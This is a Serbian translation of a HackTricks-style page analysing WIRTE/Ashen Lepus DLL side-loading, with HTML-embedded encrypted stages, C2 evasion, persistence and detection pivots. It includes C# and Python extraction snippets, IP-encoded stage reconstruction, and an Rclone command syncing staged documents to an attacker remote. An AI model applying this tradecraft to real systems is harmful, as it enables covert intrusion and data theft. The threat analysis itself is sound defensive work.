# <span class="translation-source-anchor" id="advanced-dll-side-loading-with-html-embedded-payload-staging"></span>Napredno bočno učitavanje DLL-a uz isporuku korisnog tereta ugrađenog u HTML

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tradecraft-overview"></span>Pregled taktika

Ashen Lepus (poznat i kao WIRTE) je naoružao ponovljiv obrazac koji povezuje bočno učitavanje DLL-a, HTML korisne terete u fazama i modularna .NET zadnja vrata kako bi se održao u diplomatskim mrežama Bliskog istoka. Ovu tehniku može da ponovi bilo koji operater jer se oslanja na:<sup>[[1]](#references)</sup>

- **Socijalni inženjering zasnovan na arhivama**: bezazleni PDF-ovi upućuju mete da preuzmu RAR arhivu sa sajta za deljenje datoteka. Arhiva sadrži EXE program za pregled dokumenata koji izgleda kao pravi, zlonamerni DLL nazvan po pouzdanoj biblioteci (npr. `netutils.dll`, `srvcli.dll`, `dwampi.dll`, `wtsapi32.dll`) i mamac `Document.pdf`.
- **Zloupotreba redosleda pretrage DLL-a**: žrtva dvaput klikne na EXE, Windows učitava DLL iz trenutnog direktorijuma, a zlonamerni učitavač (AshenLoader) izvršava se unutar pouzdanog procesa dok se otvara lažni PDF kako ne bi izazvao sumnju.
- **Isporuka u fazama korišćenjem legitimnih sistemskih alata**: svaka naredna faza (AshenStager → AshenOrchestrator → moduli) ostaje van diska do trenutka kada zatreba; isporučuje se u obliku šifrovanih blobova skrivenih u inače bezazlenim HTML odgovorima.

## <span class="translation-source-anchor" id="multi-stage-side-loading-chain"></span>Lanac višefaznog bočnog učitavanja

1. **Lažni EXE → AshenLoader**: EXE bočno učitava AshenLoader, koji izviđa sistem, šifruje ga pomoću AES-CTR-a i šalje POST zahtevom unutar rotirajućih parametara kao što su `token=`, `id=`, `q=` ili `auth=` ka putanjama koje liče na API (npr. `/api/v2/account`).<sup>[[1]](#references)</sup>
2. **Izdvajanje iz HTML-a**: C2 odaje sledeću fazu samo kada geolokacija IP adrese klijenta pokaže da se nalazi u ciljnom regionu i kada se `User-Agent` podudara sa implantom, čime se osujećuju sandbox okruženja. Kada provere prođu, HTTP telo sadrži blob `<headerp>...</headerp>` sa korisnim teretom AshenStager-a, šifrovanim pomoću Base64/AES-CTR-a.
3. **Drugo bočno učitavanje**: AshenStager se postavlja zajedno sa drugim legitimnim binarnim fajlom koji uvozi `wtsapi32.dll`. Zlonamerna kopija ubačena u binarni fajl preuzima još HTML-a, ovog puta izdvajajući `<article>...</article>` kako bi povratila AshenOrchestrator.
4. **AshenOrchestrator**: modularni .NET kontroler koji dekodira Base64 JSON konfiguraciju. Polja `tg` i `au` iz konfiguracije spajaju se i heširaju u AES ključ, koji dešifruje `xrk`. Dobijeni bajtovi služe kao XOR ključ za svaki naknadno preuzet blob modula.
5. **Isporuka modula**: svaki modul je opisan u HTML komentarima koji preusmeravaju parser na proizvoljnu oznaku, zaobilazeći statička pravila koja traže samo `<headerp>` ili `<article>`. Moduli obuhvataju održavanje prisustva (`PR*`), programe za deinstalaciju (`UN*`), izviđanje (`SN`), snimanje ekrana (`SCT`) i pregledanje datoteka (`FE`).

### <span class="translation-source-anchor" id="html-container-parsing-pattern"></span>Obrazac parsiranja HTML kontejnera

```csharp
var tag = Regex.Match(html, "<!--\s*TAG:\s*<(.*?)>\s*-->").Groups[1].Value;
var base64 = Regex.Match(html, $"<{tag}>(.*?)</{tag}>", RegexOptions.Singleline).Groups[1].Value;
var aesBytes = AesCtrDecrypt(Convert.FromBase64String(base64), key, nonce);
var module = XorBytes(aesBytes, xorKey);
LoadModule(JsonDocument.Parse(Encoding.UTF8.GetString(module)));
```

Čak i ako branioci blokiraju ili uklone određeni element, operater samo treba da promeni oznaku naznačenu u HTML komentaru da bi nastavio isporuku.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="quick-extraction-helper-python"></span>Pomoćni alat za brzo izdvajanje (Python)

```python
import base64, re, requests

html = requests.get(url, headers={"User-Agent": ua}).text
tag = re.search(r"<!--\s*TAG:\s*<(.*?)>\s*-->", html, re.I).group(1)
b64 = re.search(fr"<{tag}>(.*?)</{tag}>", html, re.S | re.I).group(1)
blob = base64.b64decode(b64)
# decrypt blob with AES-CTR, then XOR if required
```

## <span class="translation-source-anchor" id="html-staging-evasion-parallels"></span>Sličnosti sa izbegavanjem detekcije putem HTML isporuke u fazama

Nedavna istraživanja HTML krijumčarenja (Talos) ističu korisne terete skrivene kao Base64 nizovi unutar blokova `<script>` u HTML prilozima, koji se dekodiraju pomoću JavaScript-a tokom izvršavanja.<sup>[[2]](#references)</sup> Isti trik može se ponovo upotrebiti za C2 odgovore: ubaciti šifrovane blobove u oznaku script (ili drugi DOM element) i dekodirati ih u memoriji pre AES/XOR obrade, tako da stranica izgleda kao običan HTML. Talos takođe prikazuje višeslojnu zamagljenost (preimenovanje identifikatora uz Base64/Caesar/AES) unutar oznaka script, što se lako uklapa u C2 blobove isporučene kroz HTML.<sup>[[2]](#references)</sup> Relevantan je i kasniji Talosov tekst o **dodavanju lažnih podataka u skriveni tekst** : razbijanje Base64 niza nebitnim HTML komentarima ili razmacima dovoljno je da osujeti jednostavne regex izdvajivače, dok je njegovo sastavljanje u pregledaču i dalje trivijalno.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="recent-variant-notes-2024-2025"></span>Napomene o novijim varijantama (2024–2025)

- Check Point je 2024. zabeležio WIRTE kampanje koje su se i dalje oslanjale na bočno učitavanje zasnovano na arhivama, ali su kao prvu fazu koristile `propsys.dll` (stagerx64). Stager dekodira sledeći korisni teret pomoću Base64-a i XOR-a (ključ `53`), šalje HTTP zahteve sa unapred zadatim `User-Agent` nizom i izdvaja šifrovane blobove ugrađene između HTML oznaka. У једној грани, фаза је реконструисана из дугачке листе уграђених IP стрингова декодираних помоћу `RtlIpv4StringToAddressA`, а затим спојених у бајтове корисног терета.<sup>[[3]](#references)</sup>
- OWN-CERT је раније документовао WIRTE алате у којима је бочни `wtsapi32.dll` дропер штитио стрингове помоћу Base64 + TEA и користио само име DLL-а као кључ за дешифровање, а затим XOR/Base64 обфусковао податке за идентификацију хоста пре слања на C2.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="reconstructing-ip-encoded-stages"></span>Реконструкција фаза кодираних у IP адресама

WIRTE-ова грана из 2024. са `propsys.dll` показује да наредни PE не мора да буде смештен у једном непрекинутом HTML блоку. Учитавач може да смести бајтове фазе у облику стрингова са четири октета раздвојена тачкама и поново их састави помоћу `RtlIpv4StringToAddressA`, обрасца блиско повезаног са Hive-овом техником **IPfuscation** .<sup>[[3]](#references)[[5]](#references)</sup> Оперативно, ово је корисно када актер жели да HTML страница садржи оно што изгледа као безопасни IOC-ови или конфигурациони подаци, уместо очигледног Base64 корисног терета.

```python
import pathlib, re, socket

text = pathlib.Path("stage.txt").read_text(encoding="utf-8")
ips = re.findall(r'((?:\d{1,3}\.){3}\d{1,3})', text)
blob = b"".join(socket.inet_aton(ip) for ip in ips)
pathlib.Path("stage.bin").write_bytes(blob)
```

Ако реконструисани бајтови почињу са `MZ`, вероватно сте директно реконструисали следећи PE. Ако не, проверите да ли постоји почетни XOR/Base64 слој или мали делови раздвојени граничницима између адреса.

## <span class="translation-source-anchor" id="swappable-dll-names--host-rotation"></span>Променљива имена DLL-ова и ротација хостова

Велика предност овог обрасца је то што **позадински систем за учитавање HTML/AES/XOR садржаја може да остане исти, док се мења само пар за бочно учитавање**. WIRTE је током кампања ротирао између `netutils.dll`, `srvcli.dll`, `dwampi.dll`, `wtsapi32.dll` и `propsys.dll`, што је корисно зато што:<sup>[[1]](#references)[[3]](#references)</sup>

- `propsys.dll` и `wtsapi32.dll` су уобичајена имена Windows DLL-ова за које браниоци очекују да постоје у `%System32%` / `%SysWOW64%`.
- Јавни каталози као што је **HijackLibs** већ мапирају многе бинарне датотеке које ће учитати те DLL-ове из копираног директоријума апликације, што оператерима пружа алтернативне хостове без редизајнирања учитавача.
- За сваки хост треба прилагодити само скуп извоза. HTML парсер, AES/XOR рутине и учитавач модула обично се могу непромењени пренети у DLL прокси који прослеђује позиве.

За рад у офанзивној лабораторији, то значи да проблем можете поделити на **(1) проналажење стабилног потписаног хоста који локално разрешава изабрано име DLL-а** и **(2) поновну употребу исте логике учитавача HTML садржаја из фазе у том DLL-у**.

## <span class="translation-source-anchor" id="crypto--c2-hardening"></span>Криптографија и ојачавање C2-а

- **AES-CTR свуда**: актуелни учитавачи уграђују 256-битне кључеве и nonce вредности (нпр. `{9a 20 51 98 ...}`) и по избору додају XOR слој помоћу стрингова попут `msasn1.dll` пре или после дешифровања.<sup>[[1]](#references)</sup>
- **Варијације кључног материјала**: ранији учитавачи су штитили уграђене стрингове помоћу Base64 + TEA, при чему је кључ за дешифровање изведен из имена злонамерног DLL-а (нпр. `wtsapi32.dll`).<sup>[[4]](#references)</sup>
- **Раздвајање инфраструктуре и камуфлирање поддомена**: сервери за постављање су раздвојени по алатима, хостовани у различитим ASN-овима и понекад постављени иза поддомена који изгледају легитимно, па компромитовање једне фазе не открива остале.
- **Кријумчарење извиђачких података**: набројани подаци сада обухватају спискове директоријума Program Files ради откривања вредних апликација и увек се шифрују пре напуштања хоста.
- **Ротација URI-ја**: параметри упита и REST путање се мењају између кампања (`/api/v1/account?token=` → `/api/v2/account?auth=`), чиме се поништавају крхке детекције.
- **Фиксирање User-Agent-а и безбедна преусмеравања**: C2 инфраструктура одговара само на тачне UA стрингове, а у супротном преусмерава на безопасне вести или здравствене сајтове како би се уклопила у саобраћај.
- **Контролисана испорука**: приступ серверима је ограничен по географској локацији и они одговарају само стварним имплантима. Неодобрени клијенти добијају безазлен HTML.

## <span class="translation-source-anchor" id="persistence--execution-loop"></span>Постојаност и циклус извршавања

AshenStager поставља заказане задатке који се маскирају као послови одржавања Windows-а и извршавају преко `svchost.exe`, на пример:<sup>[[1]](#references)</sup>

- `C:\Windows\System32\Tasks\Windows\WindowsDefenderUpdate\Windows Defender Updater`
- `C:\Windows\System32\Tasks\Windows\WindowsServicesUpdate\Windows Services Updater`
- `C:\Windows\System32\Tasks\Automatic Windows Update`

Ovi zadaci ponovo pokreću lanac bočnog učitavanja pri pokretanju sistema ili u intervalima, čime se AshenOrchestrator-u omogućava da zatraži nove module bez ponovnog pristupa disku.

## <span class="translation-source-anchor" id="using-benign-sync-clients-for-exfiltration"></span>Korišćenje legitimnih klijenata za sinhronizaciju za eksfiltraciju

Operateri, pomoću namenski napravljenog modula, smeštaju diplomatska dokumenta u `C:\Users\Public` (dostupan svima za čitanje i ne izaziva sumnju), a zatim preuzimaju legitimnu [Rclone](https://rclone.org/) binarnu datoteku da bi sinhronizovali taj direktorijum sa skladištem kojim upravljaju napadači. Unit42 navodi da je ovo prvi put da je primećeno da ovaj akter koristi Rclone za eksfiltraciju, što se uklapa u širi trend zloupotrebe legitimnih alata za sinhronizaciju kako bi se uklopili u uobičajeni mrežni saobraćaj:<sup>[[1]](#references)</sup>

1. **Priprema**: kopiranje/prikupljanje ciljnih datoteka u `C:\Users\Public\{campaign}\`.
2. **Konfigurisanje**: isporuka Rclone konfiguracije koja upućuje na HTTPS krajnju tačku pod kontrolom napadača (npr. `api.technology-system[.]com`).
3. **Sinhronizacija**: pokretanje `rclone sync "C:\Users\Public\campaign" remote:ingest --transfers 4 --bwlimit 4M --quiet` kako bi saobraćaj ličio na uobičajene rezervne kopije u oblaku.

Pošto se Rclone često koristi za legitimne postupke pravljenja rezervnih kopija, branioci moraju da obrate pažnju na neuobičajena pokretanja (nove binarne datoteke, sumnjive udaljene lokacije ili iznenadnu sinhronizaciju sadržaja iz `C:\Users\Public`).

## <span class="translation-source-anchor" id="detection-pivots"></span>Tačke za otkrivanje

- Uključite upozorenje za **potpisane procese** koji neočekivano učitavaju DLL-ove sa putanja na koje korisnik može da upisuje (filteri Procmon-a + `Get-ProcessMitigation -Module`), naročito kada se nazivi DLL-ova poklapaju sa `netutils`, `srvcli`, `dwampi`, `wtsapi32` ili `propsys`.<sup>[[6]](#references)</sup>
- Pregledajte sumnjive HTTPS odgovore u potrazi za **velikim Base64 blokovima ugrađenim u neuobičajene oznake** ili zaštićenим коментарима `<!-- TAG: <xyz> -->`.
- Prvo normalizujte HTML: **uklonite komentare i sažmite višestruke razmake pre izdvajanja Base64 sadržaja**, jer izbegavanje detekcije tehnikom skrivanja teksta i ubacivanja nasumičnih znakova može da podeli sadržaj između komentara.
- Proširite potragu u HTML-u na **Base64 nizove unutar blokova `<script>`** (priprema nalik HTML smuggling-u) koji se dekodiraju pomoću JavaScript-a pre obrade AES/XOR algoritmom.
- Tražite ponovljene pozive funkcije **`RtlIpv4StringToAddressA`, praćene sastavljanjem bafera**, naročito kada su okolni nizovi duge liste IPv4 adresa, a ne stvarne mrežne mete.
- Tražite **zakazane zadatke** koji pokreću `svchost.exe` sa argumentima koji nisu uobičajeni za uslugu ili upućuju nazad na direktorijume droppera.
- Pratite **C2 preusmeravanja** koja vraćaju sadržaj samo za tačne nizove `User-Agent`, a u suprotnom preusmeravaju na legitimne vesti/zdravstvene domene.
- Pratite pojavu **Rclone** binarnih datoteka van lokacija kojima upravlja IT, novih datoteka `rclone.conf` ili zadataka sinhronizacije koji preuzimaju sadržaj iz direktorijuma za pripremu, kao što je `C:\Users\Public`.

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Hamasu povezan Ashen Lepus cilja diplomatske entitete na Bliskom istoku novim paketom zlonamernog softvera AshTag](https://unit42.paloaltonetworks.com/hamas-affiliate-ashen-lepus-uses-new-malware-suite-ashtag/)
- [2] [Skriveno između oznaka: uvid u tehnike izbegavanja detekcije u HTML smuggling-u](https://blog.talosintelligence.com/hidden-between-the-tags-insights-into-evasion-techniques-in-html-smuggling/)
- [3] [Pretnju predstavlja akter WIRTE povezan sa Hamasom, koji nastavlja operacije na Bliskom istoku i prelazi na ometajuće aktivnosti](https://research.checkpoint.com/2024/hamas-affiliated-threat-actor-expands-to-disruptive-activity/)
- [4] [WIRTE: u potrazi za izgubljenim vremenom](https://www.own.security/en/ressources/blog/wirte-analyse-campagne-cyber-own-cert)
- [5] [Hive ransomware primenjuje novu tehniku IPfuscation radi izbegavanja detekcije](https://www.sentinelone.com/blog/hive-ransomware-deploys-novel-ipfuscation-technique/)
- [6] [Moguće bočno učitavanje sistemskih DLL-ova sa lokacija koje nisu sistemske](https://detection.fyi/sigmahq/sigma/windows/image_load/image_load_side_load_from_non_system_location/)
- [7] [Začinjavanje pretnji putem e-pošte skrivanjem teksta i ubacivanjem nasumičnih znakova](https://blog.talosintelligence.com/seasoning-email-threats-with-hidden-text-salting/)

{{#include ../../../banners/hacktricks-training.md}}
